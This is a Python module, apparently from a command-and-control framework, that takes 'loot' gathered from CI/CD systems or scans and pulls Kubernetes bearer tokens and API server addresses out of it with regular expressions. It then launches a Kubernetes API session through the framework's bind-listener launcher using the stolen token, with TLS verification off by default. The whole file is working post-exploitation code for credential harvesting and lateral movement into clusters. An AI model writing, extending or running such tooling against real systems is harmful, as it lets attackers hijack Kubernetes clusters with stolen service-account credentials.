#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bridge CI/CD or scan loot into Kubernetes API sessions."""

from __future__ import annotations

import json
import re
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

from lib.c2.bind_listener_launcher import launch_bind_listener


class KubeTokenExtractor:
    """Extract API server URLs and bearer tokens from text/loot."""

    JWT_PATTERN = re.compile(r"\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b")
    API_PATTERNS = (
        re.compile(r"https?://[A-Za-z0-9._:-]+(?::\d+)?/api(?:/v1)?", re.I),
        re.compile(r"https?://[A-Za-z0-9._:-]+:6443\b", re.I),
        re.compile(r"(?i)\b(KUBERNETES_(?:SERVICE_)?HOST|API_SERVER)\s*[:=]\s*['\"]?([^\s'\"#]+)"),
        re.compile(r"(?i)server:\s*(https?://[^\s]+)", re.I),
    )
    TOKEN_KV = re.compile(
        r"(?i)(?:KUBE_(?:TOKEN|BEARER)|SA_TOKEN|SERVICE_ACCOUNT_TOKEN|bearerToken)\s*[:=]\s*['\"]?([^\s'\"#]{20,})"
    )

    def extract_tokens(self, text: str) -> List[str]:
        seen = set()
        tokens: List[str] = []
        for match in self.JWT_PATTERN.finditer(text or ""):
            val = match.group(0)
            if val not in seen:
                seen.add(val)
                tokens.append(val)
        for match in self.TOKEN_KV.finditer(text or ""):
            val = match.group(1)
            if val not in seen:
                seen.add(val)
                tokens.append(val)
        return tokens

    def extract_api_server(self, text: str, *, default_host: str = "") -> str:
        blob = text or ""
        for pattern in self.API_PATTERNS[:2]:
            match = pattern.search(blob)
            if match:
                url = match.group(0).rstrip("/")
                if url.endswith("/api") or url.endswith("/api/v1"):
                    return url.rsplit("/api", 1)[0]
                return url
        for match in self.API_PATTERNS[3].finditer(blob):
            return match.group(1).strip().rstrip("/")
        host = (default_host or "").strip()
        if not host:
            return ""
        if host.startswith("http"):
            return host.rstrip("/")
        return f"https://{host}:6443"

    def parse_loot(self, payload: Any) -> Tuple[str, str]:
        text_blobs: List[str] = []
        if isinstance(payload, str):
            text_blobs.append(payload)
        elif isinstance(payload, dict):
            text_blobs.append(json.dumps(payload))
            for key in ("token", "kube_token", "bearer", "api_server", "kubernetes_api"):
                if payload.get(key):
                    text_blobs.append(str(payload[key]))
            for finding in payload.get("findings") or []:
                text_blobs.append(json.dumps(finding))
        elif isinstance(payload, list):
            text_blobs.append(json.dumps(payload))
        blob = "\n".join(text_blobs)
        tokens = self.extract_tokens(blob)
        api = self.extract_api_server(blob)
        return api, tokens[0] if tokens else ""


class KubeLootTokenBridge(KubeTokenExtractor):
    """Spawn Kubernetes listener sessions from extracted credentials."""

    def read_loot_file(self, path: Path) -> Any:
        if not path.is_file():
            return None
        raw = path.read_text(encoding="utf-8", errors="replace")
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return raw

    def spawn_kubernetes_session(
        self,
        framework,
        *,
        api_server: str,
        token: str = "",
        namespace: str = "default",
        insecure: bool = True,
        ca_file: str = "",
    ) -> Optional[str]:
        server = (api_server or "").strip()
        if not server:
            return None
        if not server.startswith("http"):
            server = f"https://{server}"
        parsed = urlparse(server)
        if not parsed.port and parsed.scheme == "https":
            if ":6443" not in server:
                server = f"{server}:6443" if server.count(":") == 1 else server

        return launch_bind_listener(
            framework,
            "listeners/container/kubernetes_api",
            {
                "api_server": server,
                "token": token,
                "namespace": namespace,
                "insecure": insecure,
                "ca_file": ca_file,
            },
        )